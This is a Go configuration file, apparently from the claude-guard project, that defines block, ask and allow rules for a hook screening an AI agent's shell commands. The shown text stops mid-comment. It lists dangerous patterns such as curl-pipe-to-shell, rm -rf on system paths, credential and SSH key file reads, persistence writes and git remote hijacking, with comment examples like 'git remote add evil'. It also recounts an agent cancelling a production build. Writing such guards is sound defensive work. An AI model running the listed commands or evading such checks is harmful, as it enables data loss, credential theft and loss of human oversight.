package config

import (
	"os"
	"path/filepath"

	"github.com/RobinUS2/claude-guard/internal/rules"
	"github.com/RobinUS2/claude-guard/internal/shellparse"
)

// DefaultBlockRules returns the compiled-in tier 1 rule set.
// These are evaluated first, unconditionally, against every Bash call.
// They are written directly in Go so a broken YAML config cannot disable them.
func DefaultBlockRules() []rules.Rule {
	return []rules.Rule{
		// sudo/doas/su always require user review
		&rules.ProgramIs{
			RuleName: "sudo-anything",
			Programs: []string{"sudo", "doas", "su"},
			Reason:   "sudo/doas/su requires explicit user approval",
		},

		// cp over a path where executables live. In-place rewrite
		// SIGKILLs anything currently running that image — including
		// claude-guard's own PreToolUse hook, which wedges the session.
		// `install` and `mv` rename instead, and stay allowed.
		&rules.CopyOntoExecutable{
			RuleName: "cp-over-executable-path",
			Programs: []string{"cp"},
			DestPrefixes: []string{
				"$HOME/.claude/bin",
				"$HOME/go/bin",
				"$HOME/.local/bin",
				"$HOME/bin",
				"/usr/local/bin",
				"/usr/local/sbin",
				"/opt/homebrew/bin",
				"/opt/homebrew/sbin",
				"/usr/bin", "/usr/sbin",
				"/bin", "/sbin",
			},
			Reason: "cp rewrites the destination in place and SIGKILLs any process running " +
				"that binary — including claude-guard's own hook, which deadlocks the session",
		},

		// rm -rf on system or home directories
		&rules.BlockedCommand{
			RuleName: "rm-rf-system",
			Programs: []string{"rm"},
			RequireFlagsAny: [][]string{
				{"-r", "-R", "--recursive"},
				{"-f", "--force"},
			},
			TargetPaths: []string{
				"/",
				"/etc", "/usr", "/var", "/opt",
				"/bin", "/sbin",
				"/home", "/Users",
				"/System", "/Library", // macOS
				"/boot", "/lib", "/root",
				// Darwin canonical paths — /etc, /var, /tmp are
				// symlinks into /private on macOS. Listed explicitly
				// so `rm -rf /private/etc` is also blocked (the
				// literal prefix check doesn't follow symlinks).
				"/private/etc", "/private/var", "/private/tmp",
				"/private/var/root", // root's home on darwin
				// `~` normalizes to `$HOME`. BlockedCommand.Eval also
				// consults HasEnvVarArg("HOME","PWD") when any TargetPath
				// starts with `$HOME`, catching `rm -rf "$HOME"` /
				// `rm -rf $HOME` / `rm -rf "$PWD"` which have empty
				// positional slots due to unresolvable ParamExp.
				"~",
			},
			Reason: "rm -rf on system/home directory",
		},

		// find with -delete on protected directories
		&rules.BlockedCommand{
			RuleName: "find-delete-system",
			Programs: []string{"find"},
			// find uses long-form -delete; require it at all, no flag-group needed
			// (BlockedCommand will match if RequireFlagsAny is empty, so we use
			// a single-group spec that accepts any of the destructive flags)
			RequireFlagsAny: [][]string{
				{"-delete", "-exec"},
			},
			TargetPaths: []string{
				"/", "/etc", "/usr", "/var", "/home", "/Users", "/System", "/Library",
				"/private/etc", "/private/var", "/private/tmp", "/private/var/root",
				"~",
			},
			Reason: "find -delete/-exec on system/home directory",
		},

		// curl | sh and variants
		&rules.PipeToShell{
			RuleName:       "curl-pipe-sh",
			SourcePrograms: []string{"curl", "wget", "fetch", "http", "httpie"},
			SinkPrograms:   []string{"sh", "bash", "zsh", "fish", "dash", "ksh", "/bin/sh", "/bin/bash"},
			Reason:         "remote code execution via pipe to shell",
		},

		// bash <(curl ...) and variants
		&rules.ProcSubToShell{
			RuleName:     "procsub-to-shell",
			SinkPrograms: []string{"sh", "bash", "zsh", "fish", "dash", "ksh"},
			Reason:       "remote code execution via process substitution",
		},

		// force push to protected branches
		&rules.GitForcePush{
			RuleName:          "git-force-push-protected",
			ProtectedBranches: []string{"main", "master", "production", "prod", "release", "develop", "trunk"},
			Reason:            "force push to protected branch",
		},

		// git checkout/restore with a whole-tree pathspec ("." or "./") —
		// silently overwrites uncommitted changes on every tracked file,
		// no confirmation prompt. See rules.GitDestructiveCheckout doc
		// comment for the incident that motivated this.
		&rules.GitDestructiveCheckout{
			RuleName: "git-destructive-checkout-whole-tree",
			Reason:   "git checkout/restore targeting the whole working tree (\".\") silently discards uncommitted changes on every tracked file — run git status and stash/commit first, or target a specific path instead of \".\"",
		},

		// SSH file access from non-ssh programs — covers private keys
		// AND auxiliary SSH files (authorized_keys, known_hosts,
		// config) because an attacker writing to authorized_keys
		// establishes persistence just as surely as exfiling a
		// private key. ExcludePrograms covers the SSH tool family
		// that legitimately reads these (`ssh-add ~/.ssh/id_rsa`,
		// `git` reading ~/.ssh/config for deploy keys, etc.).
		//
		// NOTE: this rule supersedes a narrower `~/.ssh/*` entry
		// previously in `extended-credentials`, which lacked
		// ExcludePrograms and broke ssh-add. Keeping the rule name
		// `ssh-private-key` for log-continuity even though it now
		// covers more than just private keys.
		&rules.PathAccess{
			RuleName: "ssh-private-key",
			Paths: []string{
				"~/.ssh/id_*", "**/.ssh/id_*",
				"~/.ssh/authorized_keys", "**/.ssh/authorized_keys",
				"~/.ssh/known_hosts", "**/.ssh/known_hosts",
				"~/.ssh/config", "**/.ssh/config",
			},
			ExcludePrograms: []string{"ssh", "ssh-add", "ssh-keygen", "ssh-copy-id", "git", "gh"},
			Reason:          "access to SSH file outside of ssh-family tools",
		},

		// GPG/AWS/GCP credential file access
		&rules.PathAccess{
			RuleName:        "credential-files",
			Paths:           []string{"~/.aws/credentials", "~/.gnupg/secring.gpg", "~/.config/gcloud/application_default_credentials.json"},
			ExcludePrograms: []string{"aws", "gpg", "gpg2", "gcloud"},
			Reason:          "access to cloud/pgp credential file",
		},

		// System credential files
		&rules.PathAccess{
			RuleName: "system-credentials",
			Paths:    []string{"/etc/shadow", "/etc/master.passwd", "/etc/sudoers", "/etc/sudoers.d/*"},
			Reason:   "access to system credential file",
		},

		// Persistence / tamper paths — shell init files and system
		// DNS that, when written, establish attacker persistence
		// (next login runs the malicious line) or redirect traffic
		// (hosts file override). Reads are fine; writes via redir
		// target are what matters and step 5's redir-aware PathAccess
		// catches them.
		&rules.PathAccess{
			RuleName: "persistence-tamper",
			Paths: []string{
				"~/.bashrc", "~/.bash_profile", "~/.bash_login", "~/.profile",
				"~/.zshrc", "~/.zprofile", "~/.zlogin", "~/.zshenv",
				"~/.config/fish/config.fish",
				"~/.tmux.conf",
				"~/.vimrc", "~/.config/nvim/init.vim", "~/.config/nvim/init.lua",
				"/etc/hosts", "/etc/resolv.conf",
				"/private/etc/hosts", "/private/etc/resolv.conf",
			},
			WriteOnly: true, // reading these files is fine; only writes establish persistence
			Reason:    "write to shell init / dns / editor config would establish persistence",
		},

		// Extended credential file coverage — red-team report H-1
		// enumerates ~10 path shapes not covered by the legacy rules.
		// ExcludePrograms intentionally narrow: vendor tools reading
		// their OWN config via a flag (e.g. `kubectl config view`)
		// don't mention the path in args and won't match PathAccess
		// anyway. A direct `cat ~/.kube/config` — which is what an
		// exfil attempt looks like — is blocked by this rule.
		&rules.PathAccess{
			RuleName: "extended-credentials",
			Paths: []string{
				// macOS
				"~/Library/Keychains/*", "~/Library/Keychains/**",
				"~/Library/Cookies/*", "~/Library/Cookies/**",
				// GitHub CLI OAuth token
				"~/.config/gh/hosts.yml", "~/.config/gh/*",
				// Basic-auth + machine creds (curl/wget/ftp read this
				// implicitly — DIRECT read is the exfil vector)
				"~/.netrc",
				// Docker registry tokens
				"~/.docker/config.json", "~/.docker/*",
				// Kubernetes — contexts, cluster creds, tokens
				"~/.kube/config", "~/.kube/*",
				// PyPI upload tokens
				"~/.pypirc",
				// Git config often contains credential.helper / signing
				// key; .git-credentials is plaintext store.
				"~/.gitconfig", "~/.git-credentials",
				// SSH files are covered by the dedicated
				// `ssh-private-key` rule above (which has
				// ExcludePrograms for ssh-add, ssh-keygen etc.).
				// Leaving ~/.ssh/* OUT of extended-credentials
				// avoids blocking `ssh-add ~/.ssh/id_rsa`.
				// AWS — widen. `config` holds MFA ARNs, `sso/cache`
				// holds short-lived creds.
				"~/.aws/*",
				// gcloud — widen beyond ADC json.
				"~/.config/gcloud/*",
			},
			Reason: "access to vendor/user credential file",
		},

		// Vendor-config write subcommands — these write to ~/.kube/,
		// ~/.docker/, etc. without the path appearing in the command
		// text, so PathAccess alone can't see them. Tier-1 denies
		// the specific mutating sub-verbs; legitimate auth flows
		// (gh auth login etc.) prompt the user.
		&rules.NestedSubcommand{
			RuleName: "kubectl-config-write",
			Program:  "kubectl",
			Destructive: []string{
				"config/set", "config/set-cluster", "config/set-context",
				"config/set-credentials", "config/unset",
				"config/delete-cluster", "config/delete-context",
				"config/rename-context",
			},
			Reason: "kubectl config mutation writes ~/.kube/config",
		},
		&rules.NestedSubcommand{
			RuleName: "oc-config-write",
			Program:  "oc",
			Destructive: []string{
				"config/set", "config/set-cluster", "config/set-context",
				"config/set-credentials", "config/unset",
				"config/delete-cluster", "config/delete-context",
				"config/rename-context",
			},
			Reason: "oc config mutation",
		},
		&rules.NestedSubcommand{
			RuleName: "aws-configure-write",
			Program:  "aws",
			Destructive: []string{
				"configure/set", "configure/import",
			},
			Reason: "aws configure writes ~/.aws/",
		},
		&rules.NestedSubcommand{
			RuleName: "gcloud-auth-write",
			Program:  "gcloud",
			Destructive: []string{
				"auth/login", "auth/application-default", "auth/revoke",
				"config/set", "config/unset",
			},
			Reason: "gcloud auth/config mutation",
		},
		&rules.NestedSubcommand{
			RuleName: "docker-login",
			Program:  "docker",
			Destructive: []string{
				"login", "logout",
			},
			Reason: "docker login writes ~/.docker/config.json",
		},

		// `<shell> -c '<script>'` — the inner script is opaque to the
		// outer AST parser, so no matcher can reason about what will
		// actually execute. Always prompt the user.
		&rules.ShellDashC{
			RuleName: "shell-dash-c",
			Shells:   []string{"sh", "bash", "zsh", "fish", "dash", "ksh", "tcsh", "csh"},
			Reason:   "shell -c wraps an opaque script string that isn't AST-analyzable",
		},

		// Script interpreters with inline-code flags — same opaque-script
		// risk as `bash -c`, just different flag conventions. Python
		// uses `-c`, Perl/Ruby/Node use `-e` (Node also accepts
		// `--eval`).
		&rules.ScriptInterpreterExec{
			RuleName:     "script-interpreter-exec",
			Interpreters: []string{"python", "python3", "perl", "ruby", "node"},
			ExecFlags:    []string{"-c", "-e", "--eval"},
			Reason:       "script interpreter with inline code (-c / -e) wraps opaque code",
		},

		// Script interpreter path traversal — blocks `python3 /private/tmp/claude-501/../../../etc/evil.py`
		// and similar attempts to escape a trusted directory prefix via `..` components.
		// The tier-2 scratchpad-interpreter rule rejects these with NoMatch (the `..` guard),
		// but that only causes a fall-through; this tier-1 rule turns it into a hard deny.
		&rules.ScriptInterpreterPathTraversal{
			RuleName:     "script-interpreter-path-traversal",
			Interpreters: []string{"python", "python3", "perl", "ruby", "node"},
			Reason:       "path traversal (..) in interpreter script arg can escape trusted directory",
		},

		// git config writes — tier-2 `git-readonly` allows `git config`
		// for the common read shapes (`git config user.name`,
		// `git config --list`), but `git config user.signingkey EVIL`
		// or `git config core.hooksPath /tmp/hooks` are supply-chain
		// attacks. GitConfigWrite uses a flag-decision-tree (not
		// positional counting alone) so `--get-regexp` reads aren't
		// misclassified as writes.
		&rules.GitConfigWrite{
			RuleName: "git-config-write",
			Reason:   "git config write requires user approval",
		},
		// git remote mutations — tier-2 `git-readonly` allows
		// `git remote` / `git remote -v` / `git remote show`, but
		// `git remote add evil https://evil.git` / `git remote set-url`
		// hijack future pushes. Denied here.
		&rules.NestedSubcommand{
			RuleName: "git-remote-mutation",
			Program:  "git",
			Destructive: []string{
				"remote/add",
				"remote/remove",
				"remote/rm",
				"remote/rename",
				"remote/set-url",
				"remote/set-branches",
				"remote/set-head",
				"remote/prune",
				"remote/update",
			},
			Reason: "git remote mutation requires user approval",
		},

		// gh critical verbs — tier-1 hard block reserved for shapes the
		// operator cannot meaningfully approve in-context: irreversible
		// data loss, principal-level identity takeover, or arbitrary-code
		// wrappers. Routine-but-destructive verbs (`pr/merge`, `pr/close`,
		// `issue/close`, `run/rerun`, `workflow/run`, repo-scoped
		// `secret/set`, `variable/set`, …) are NOT in this list — they
		// fall through to the LLM tier / user prompt so the operator can
		// eyeball the exact target and approve. Blocking them outright
		// broke legitimate DevOps flows (CI secret wiring, workload
		// identity setup) without a safety benefit the prompt wouldn't
		// also provide.
		&rules.NestedSubcommand{
			RuleName: "gh-destructive",
			Program:  "gh",
			Destructive: []string{
				// data loss — repos, PRs, issues, runs
				"repo/delete", "repo/archive",
				"pr/delete", "issue/delete", "run/delete",
				// principal-level identity takeover — changes WHICH
				// account subsequent gh calls operate as. Can't be
				// undone without the user noticing.
				"auth/login", "auth/logout", "auth/switch",
				"auth/token", "auth/refresh", "auth/setup-git",
				// machine-level identity — adding an SSH/GPG key grants
				// persistent access outside the current gh session.
				"ssh-key/add", "ssh-key/delete",
				"gpg-key/add", "gpg-key/delete",
				// arbitrary-code wrappers
				"alias/set", "alias/delete", "alias/import",
				"extension/install", "extension/exec", "extension/remove", "extension/upgrade",
				// cloud VM control
				"codespace/create", "codespace/delete", "codespace/ssh", "codespace/stop",
				// `gh api graphql` supports arbitrary mutations via
				// `-f query='mutation { … }'`. Any graphql = deny.
				"api/graphql",
			},
			Reason: "gh critical verb (data loss, identity takeover, or code wrapper)",
		},

		// terraform state mutations — `state rm`, `state mv`, etc.
		// mutate state without touching infrastructure, which then
		// causes the next `terraform apply` to recreate resources
		// (data loss). `terraform import` is also a state mutation.
		// The outer `terraform-readonly` tier-2 rule approves reads
		// (`terraform plan`, `terraform state list`). This deny list
		// carves out the specific destructive verbs so they prompt
		// the user even though tier-2 would otherwise approve them.
		&rules.NestedSubcommand{
			RuleName: "terraform-state-mutation",
			Program:  "terraform",
			Destructive: []string{
				"state/rm",
				"state/mv",
				"state/push",
				"state/replace-provider",
				"state/rename",
				// "import" removed: terraform import is recoverable (undo with
				// `terraform state rm`) — prompt the user instead of hard-blocking.
			},
			Reason: "terraform state mutation requires user approval",
		},
		// terraform destroy is irreversible — always require user approval.
		// Cannot be auto-approved via the session-sequence tier because Tier 1
		// fires unconditionally before any session tier.
		&rules.AnchoredCommand{
			RuleName:         "terraform-destroy-standalone",
			Programs:         []string{"terraform"},
			RequireSubcmdAny: []string{"destroy"},
		},

		// gcloud stateful-service deletion — instance/database/backup
		// removal for the managed data stores. These are 3-level
		// noun/noun/verb shapes (`gcloud sql instances delete NAME`) that
		// tier-2 gcloudReadonly already refuses to auto-allow (ForbidVerbs
		// includes "delete"), but without this rule they'd fall through to
		// the tier-4 LLM classifier, which is APPROVE-ONLY — a misjudged
		// "safe cleanup" verdict would delete a database or backup with
		// zero human confirmation. Read (list/describe/export) and create
		// verbs are untouched; only the irreversible delete verb is
		// blocked, matching the terraform-destroy / gh-repo-delete
		// precedent above.
		//
		// gcloudWithReleaseTracks additionally covers `gcloud alpha ...`
		// / `gcloud beta ...` — the release-track token shifts every
		// positional by one, so a bare noun/noun/verb spec would
		// otherwise silently miss `gcloud beta sql instances delete X`.
		&rules.NestedSubcommand{
			RuleName: "gcloud-destructive-data",
			Program:  "gcloud",
			Destructive: gcloudWithReleaseTracks([]string{
				"sql/instances/delete",
				"sql/databases/delete",
				"sql/backups/delete",
				"spanner/instances/delete",
				"spanner/databases/delete",
				"spanner/backups/delete",
				"firestore/databases/delete",
				"redis/instances/delete",
				"bigtable/instances/delete",
				"bigtable/clusters/delete",
				"alloydb/instances/delete",
				"alloydb/clusters/delete",
				"alloydb/backups/delete",
				"memcache/instances/delete",
			}),
			Reason: "gcloud database/backup deletion requires user approval",
		},

		// gsutil bucket removal — `gsutil rb` always deletes a whole
		// bucket (no partial/safe variant), and `gsutil rm -r` recursively
		// wipes every object under a prefix — the GCS equivalent of
		// `rm -rf`. Plain non-recursive `gsutil rm gs://bucket/one-file`
		// is left alone (common, low-blast-radius cleanup) and falls
		// through to the normal prompt.
		&rules.NestedSubcommand{
			RuleName:    "gsutil-bucket-delete",
			Program:     "gsutil",
			Destructive: []string{"rb"},
			Reason:      "gsutil bucket removal requires user approval",
		},
		&rules.NestedSubcommand{
			RuleName:        "gsutil-recursive-rm",
			Program:         "gsutil",
			Destructive:     []string{"rm"},
			RequireFlagsAny: [][]string{{"-r", "-R"}},
			Reason:          "gsutil recursive rm (bucket/prefix wipe) requires user approval",
		},

		// bq rm deletes a BigQuery table or dataset outright — unlike a
		// filesystem `rm`, there's no "just one row" safe subset, so the
		// verb is blocked unconditionally regardless of flags.
		&rules.NestedSubcommand{
			RuleName:    "bq-rm",
			Program:     "bq",
			Destructive: []string{"rm"},
			Reason:      "bq table/dataset deletion requires user approval",
		},

		// kubectl/oc namespace and volume-claim deletion — wipes an
		// entire environment or the backing data of a stateful workload.
		// Other `delete` targets (pod, deployment, service) are
		// recoverable from manifests/replicas and are intentionally left
		// to the normal prompt/LLM tier.
		&rules.NestedSubcommand{
			RuleName: "kubectl-destructive-data",
			Program:  "kubectl",
			Destructive: []string{
				"delete/namespace", "delete/ns",
				"delete/pvc", "delete/persistentvolumeclaim",
				"delete/pv", "delete/persistentvolume",
			},
			Reason: "kubectl namespace/volume deletion requires user approval",
		},
		&rules.NestedSubcommand{
			RuleName: "oc-destructive-data",
			Program:  "oc",
			Destructive: []string{
				"delete/namespace", "delete/ns",
				"delete/pvc", "delete/persistentvolumeclaim",
				"delete/pv", "delete/persistentvolume",
			},
			Reason: "oc namespace/volume deletion requires user approval",
		},

		// docker/podman volume deletion — `volume rm` and `volume prune`
		// destroy container-backed data (e.g. database volumes) that
		// isn't recoverable from the image.
		&rules.NestedSubcommand{
			RuleName:    "docker-volume-destructive",
			Program:     "docker",
			Destructive: []string{"volume/rm", "volume/prune"},
			Reason:      "docker volume deletion requires user approval",
		},
		&rules.NestedSubcommand{
			RuleName:    "podman-volume-destructive",
			Program:     "podman",
			Destructive: []string{"volume/rm", "volume/prune"},
			Reason:      "podman volume deletion requires user approval",
		},

		// `docker compose down -v` / `docker-compose down -v` — the `-v`/
		// `--volumes` flag additionally deletes named volumes, which is
		// where persistent (e.g. database) data lives. Plain `down`
		// (no volume flag) just stops/removes containers and is left to
		// the normal prompt/LLM tier.
		&rules.NestedSubcommand{
			RuleName:        "docker-compose-down-volumes",
			Program:         "docker",
			Destructive:     []string{"compose/down"},
			RequireFlagsAny: [][]string{{"-v", "--volumes"}},
			Reason:          "docker compose down --volumes deletes persistent data, requires user approval",
		},
		&rules.NestedSubcommand{
			RuleName:        "docker-compose-standalone-down-volumes",
			Program:         "docker-compose",
			Destructive:     []string{"down"},
			RequireFlagsAny: [][]string{{"-v", "--volumes"}},
			Reason:          "docker-compose down --volumes deletes persistent data, requires user approval",
		},
	}
}

// gcloudWithReleaseTracks returns specs plus their "alpha"/"beta"
// release-track variants. `gcloud beta sql instances delete X` shifts
// every positional by one versus `gcloud sql instances delete X`, so a
// literal noun/noun/verb spec would otherwise silently miss the
// release-track form.
func gcloudWithReleaseTracks(specs []string) []string {
	out := make([]string, 0, len(specs)*3)
	for _, s := range specs {
		out = append(out, s, "alpha/"+s, "beta/"+s)
	}
	return out
}

// DefaultAskReminderRules returns the "last resort" soft rules. A match
// surfaces the normal permission dialog (Ask) with a reason + hint instead of
// silently allowing, nudging toward the Studio API / MCP over direct database
// access. These do NOT block — the user can approve when the API genuinely
// can't do the job. They run after Tier 1 (block/freeze) so a real security
// deny always wins, but before Tier 2 allow so a `make …-pg-…` wrapper that
// would otherwise auto-approve still prompts.
func DefaultAskReminderRules() []rules.Rule {
	return []rules.Rule{
		// Direct database client binaries + the Cloud SQL proxy.
		&rules.ProgramIs{
			RuleName: "prefer-api:db-client",
			Programs: []string{
				"psql", "pg_dump", "pg_restore",
				"mysql", "mariadb", "mysqldump",
				"mongo", "mongosh",
				"redis-cli",
				"sqlite3",
				"cloud-sql-proxy", "cloud_sql_proxy",
			},
			Reason: "Direct database access is a last resort. Prefer the Studio API or MCP tools first.",
		},
		// `make` wrappers that open a direct DB connection (e.g.
		// `make staging-pg-proxy-bg`, `make prod-pg-shell`, `*-pg-migrate`).
		&rules.ProgramArgContains{
			RuleName: "prefer-api:make-db-target",
			Programs: []string{"make"},
			Substrs:  []string{"-pg-", "pg-proxy", "pg-shell", "pg-migrate", "pg-dump"},
			Reason:   "This make target opens a direct DB connection. Prefer the Studio API or MCP tools first.",
		},
		// `gh api` with mutating HTTP methods — moved here from Tier 1 block
		// (2026-07-15, at Robin's request): these are legitimate, sometimes
		// necessary actions (repo settings, rulesets, branch protection)
		// that Claude can't diff-review the way a file edit can, so instead
		// of a hard block they now surface a real confirmation prompt. Ask
		// (this tier) is deterministic and runs before Tier 4 LLM, so it
		// can't be silently auto-approved the way just deleting the Tier 1
		// rule and falling through to the LLM tier would risk.
		//
		// PR review creation and inline comment creation are still
		// unconditional Tier 2 allows (AllowPathSuffixes below) — scoped to
		// a single PR, no data loss, fully auditable on GitHub, never needed
		// a prompt in the first place.
		&rules.GhApiMutation{
			RuleName:          "gh-api-mutation",
			MutatingVerbs:     []string{"DELETE", "POST", "PATCH", "PUT"},
			AllowPathSuffixes: []string{"/reviews", "/comments"},
			Reason:            "gh api with mutating HTTP method",
		},
	}
}

// DefaultAlwaysAskRules returns the compiled-in always-ask rules (engine tier
// 1.56). A match forces the normal permission prompt in every mode and cannot
// be overridden by tier 2, the cache, the LLM tier or the legacy allow-list.
//
// gcloud builds cancel (Robin, 2026-11-17): a session cancelled the production
// release gate build by matching on commit instead of checking the trigger,
// and the guard auto-approved it. Not a deny: the release manager legitimately
// cancels superseded staging builds, so a human confirms each time.
func DefaultAlwaysAskRules() []rules.Rule {
	return []rules.Rule{
		&rules.GcloudBuildsCancel{
			RuleName: "gcloud-builds-cancel",
			Reason:   BuildsCancelReason,
		},
	}
}

// BuildsCancelReason is the text the human sees in the permission prompt.
const BuildsCancelReason = "gcloud builds cancel: read the build's trigger first; only superseded builds of the staging deploy or PR gate trigger may be cancelled, never a production trigger or a release PR build, never selected by commit match"

// DefaultAllowRules returns the compiled-in tier 2 rule set. These are
// AST-anchored allow rules — they only match when the command has no
// redirections, pipes, subshells, or command substitution, AND the
// program is fully resolved to a literal.
func DefaultAllowRules() []rules.Rule {
	// Define individual rules as variables so they can be referenced both
	// as standalone tier 2 rules AND as inner rules for PipelineReadonly
	// and LoopReadonly.

	// Read-only POSIX and text tools.
	//
	// `env`, `awk`, `sed`, `find` are deliberately NOT in this list:
	//   - env is a wrapper program (`env rm -rf /etc` runs rm, but
	//     the outer call's Program is `env`, so rm-rf-system can't
	//     see it).
	//   - awk has `system()` / `getline "cmd"` / pipe-to shell
	//     escapes that aren't flag-filterable.
	//   - GNU sed has the `e` command (exec) and `w` command (write
	//     file). Same escape problem.
	//   - find has `-exec` / `-execdir` / `-delete` / `-fprint*`.
	//     Its own narrower `find-readonly` rule below handles the
	//     safe shape; keeping it out of posix-readonly ensures
	//     `find -exec rm …` doesn't short-circuit to allow.
	// All four fall through to the LLM tier.
	posixReadonly := &rules.AnchoredCommand{
		RuleName: "posix-readonly",
		Programs: []string{
			"ls", "dir", "vdir",
			"cat", "head", "tail", "wc", "sort", "uniq",
			"grep", "rg", "ripgrep", "ack", "ag",
			"tree", "file", "stat",
			"du", "df",
			"which", "whereis", "type",
			"printenv", "id", "whoami", "hostname", "uname", "pwd",
			"echo", "printf", "date",
			// No side effects; common in `until [ -s f ]; do sleep 5; done`.
			"sleep", "true", "false", "test", "[",
			"jq", "yq",
			"cmp", "diff",
			"tar", "zcat", "gzcat",
			"xxd", "od", "hexdump",
		},
	}

	// find — safe when no destructive flag. `-fprint`, `-fprintf`,
	// `-fls` all write to files; added per red-team review.
	findReadonly := &rules.AnchoredCommand{
		RuleName:    "find-readonly",
		Programs:    []string{"find"},
		ForbidFlags: []string{"-delete", "-exec", "-execdir", "-fprint", "-fprintf", "-fls"},
	}

	// gofmt — all invocations safe to auto-allow. `-l`/`-d` print
	// to stdout; `-w` rewrites files in place but only with style
	// normalization (whitespace, gofmt-canonical form). It cannot
	// introduce or remove logic, and any change is trivially
	// reversible via the same tool.
	gofmtReadonly := &rules.AnchoredCommand{
		RuleName: "gofmt-readonly",
		Programs: []string{"gofmt"},
	}

	// sed — read-only, print-only shape. See SedReadonly docstring
	// for the exact restrictions.
	sedReadonly := &rules.SedReadonly{RuleName: "sed-readonly"}

	// git push (non-force) — auto-allow for standard pushes.
	// Tier 1 already blocks force-push to protected branches (git-force-push-protected).
	// This rule covers the remaining 95% of git push usage: feature branches, main
	// after review, version tags. ForbidFlags ensures --force and -f still hit the LLM.
	// --force-with-lease is intentionally NOT forbidden (safe: won't overwrite unseen commits).
	// git read-only subcommands
	gitReadonly := &rules.AnchoredCommand{
		RuleName: "git-readonly",
		Programs: []string{"git"},
		RequireSubcmdAny: []string{
			// Read commands
			"status", "log", "diff", "show", "branch", "remote",
			"blame", "rev-parse", "ls-files", "ls-tree", "describe", "config",
			// Workflow commands (safe — local operations)
			"worktree", "add", "commit", "fetch", "pull", "merge",
			"stash", "tag", "switch", "restore", "checkout",
			// NOTE: push is intentionally NOT here — all `git push` commands
			// go through Tier 2.7 (gitPushScore) for repo-aware risk scoring.
			// Low-risk pushes auto-allow there; high-risk go to LLM.
		},
	}

	// gcloud read-only — NestedSubcommandAllow handles the deep
	// subcommand tree that AnchoredCommand can't: `gcloud projects
	// list`, `gcloud compute instances list`, `gcloud iam
	// service-accounts list`. The rule requires the LAST positional
	// to be a SafeVerb (the read verb), every positional to be a
	// safe identifier (no `gs://…`, `projects/foo`, `:` shapes),
	// and blocks impersonation/credential-override flags that would
	// change the effective principal.
	//
	// Mutating verbs (`create`, `delete`, `deploy`, `update`, `set`,
	// `submit`) are absent → they fall through to LLM / user prompt.
	// Tier-1 `gcloud-auth-write` still denies config/auth mutations
	// regardless of whether tier 2 would approve.
	gcloudReadonly := &rules.NestedSubcommandAllow{
		RuleName: "gcloud-readonly",
		Programs: []string{"gcloud"},
		// gcloud is noun-verb: `gcloud projects list` — verb at tail.
		VerbPosition: rules.VerbLast,
		SafeVerbs: []string{
			"list", "describe", "get-value",
			"get-iam-policy", "get-ancestors-iam-policy",
			"list-available-services", "list-enabled-services",
			// `read` / `tail` cover `gcloud logging read` and
			// `gcloud logging tail` — readonly log queries that
			// previously fell through to the LLM tier (added 2026-05-13).
			// Adversarial cases live in bash_continue.txt: SafeVerb-padding
			// like `gcloud logging sinks delete read` must NOT auto-allow.
			// ForbidVerbs below catches that — `delete` mid-positional
			// fails the rule regardless of the tail verb.
			"read", "tail",
			"version", "help",
		},
		// Defense-in-depth against the SafeVerb-padding bypass on
		// noun-verb gcloud (`gcloud projects create list` —
		// `list` at tail satisfies VerbLast, but `create` in the
		// middle is the real action). Reject if any positional
		// matches a known destructive verb.
		//
		// Deliberately omits tokens that also serve as gcloud
		// product nouns: `run` (Cloud Run), `build`/`builds`,
		// `config`, `auth`, `iam`, `projects`, etc. Those are
		// legitimately mid-positional in read commands like
		// `gcloud run services list`, and forbidding them would
		// cause false-positive rejects. The verb-last anchor
		// still gates the final positional against SafeVerbs.
		ForbidVerbs: []string{
			"create", "delete", "deploy", "update", "set", "unset",
			"submit", "add", "remove", "import", "export",
			"enable", "disable", "revoke", "grant", "apply",
			"ssh", "scp",
			"activate", "deactivate", "attach", "detach", "push",
			"migrate", "replace", "patch", "scale", "reset",
			"rollback", "promote", "copy", "move", "clone",
			"purge", "clear", "edit",
			"install", "uninstall", "upgrade",
			"set-iam-policy", "add-iam-policy-binding", "remove-iam-policy-binding",
			"stop", "kill", "pause",
			"snapshot", "restore", "untag",
			"sign-blob", "sign-jwt", "sign-url",
		},
		ForbidFlags: []string{
			"--impersonate-service-account",
			"--account",
			"--configuration",
			"--credential-file-override",
			"--billing-project",
			"--access-token-file",
			"--quota-project",
			"--log-http",
		},
	}

	// gsutil read-only — same pattern as gcloud. `gsutil ls` (bare,
	// no bucket arg) matches; `gsutil ls gs://bucket` does NOT because
	// `gs://bucket` fails the safe-identifier check. That's by design
	// — bucket-scoped ops should go through the LLM tier or explicit
	// user approval.
	gsutilReadonly := &rules.NestedSubcommandAllow{
		RuleName: "gsutil-readonly",
		Programs: []string{"gsutil"},
		// gsutil is verb-first: `gsutil ls`, `gsutil stat gs://…`.
		VerbPosition: rules.VerbFirst,
		SafeVerbs:    []string{"ls", "stat", "du", "hash", "version", "help"},
		ForbidFlags: []string{
			"--impersonate-service-account",
			"--account",
			// gsutil also accepts short top-level flags -i (impersonate),
			// -o (override boto config), -u (billing project).
			"-i",
			"-o",
			"-u",
		},
	}

	// bq (BigQuery) read-only — NestedSubcommandAllow for metadata ops
	// (`bq show`, `bq ls`, `bq head`). Real `bq query` is intentionally
	// absent here — it routes to the BQ pre-flight tier for dry-run
	// byte-budget gating. `bq query --dry_run` / `--dry-run` are allowed
	// by the separate bqDryRunUnderscore / bqDryRunHyphen rules below.
	bqReadonly := &rules.NestedSubcommandAllow{
		RuleName: "bq-readonly",
		Programs: []string{"bq"},
		// bq is verb-first: `bq show`, `bq ls`, `bq head …`.
		VerbPosition: rules.VerbFirst,
		SafeVerbs:    []string{"show", "ls", "head", "version", "help"},
		ForbidFlags: []string{
			"--service_account",
			"--service_account_credential_file",
			"--application_default_credential_file",
			"--oauth_access_token",
		},
	}

	// bq query --dry_run / --dry-run: cost-free pre-flight that only
	// estimates bytes. AnchoredCommand (not NestedSubcommandAllow) so
	// RequireFlags can gate on the dry-run flag presence. Two rules
	// because the bq CLI accepts both underscore and hyphen spellings.
	bqDryRunUnderscore := &rules.AnchoredCommand{
		RuleName:         "bq-dry-run",
		Programs:         []string{"bq"},
		RequireSubcmdAny: []string{"query"},
		RequireFlags:     []string{"--dry_run"},
	}
	bqDryRunHyphen := &rules.AnchoredCommand{
		RuleName:         "bq-dry-run-hyphen",
		Programs:         []string{"bq"},
		RequireSubcmdAny: []string{"query"},
		RequireFlags:     []string{"--dry-run"},
	}

	// gcloud logging read / tail — readonly log queries.
	//
	// gcloudReadonly (NestedSubcommandAllow) can't match these because
	// the realistic shape is `gcloud logging read severity=ERROR --limit=10`
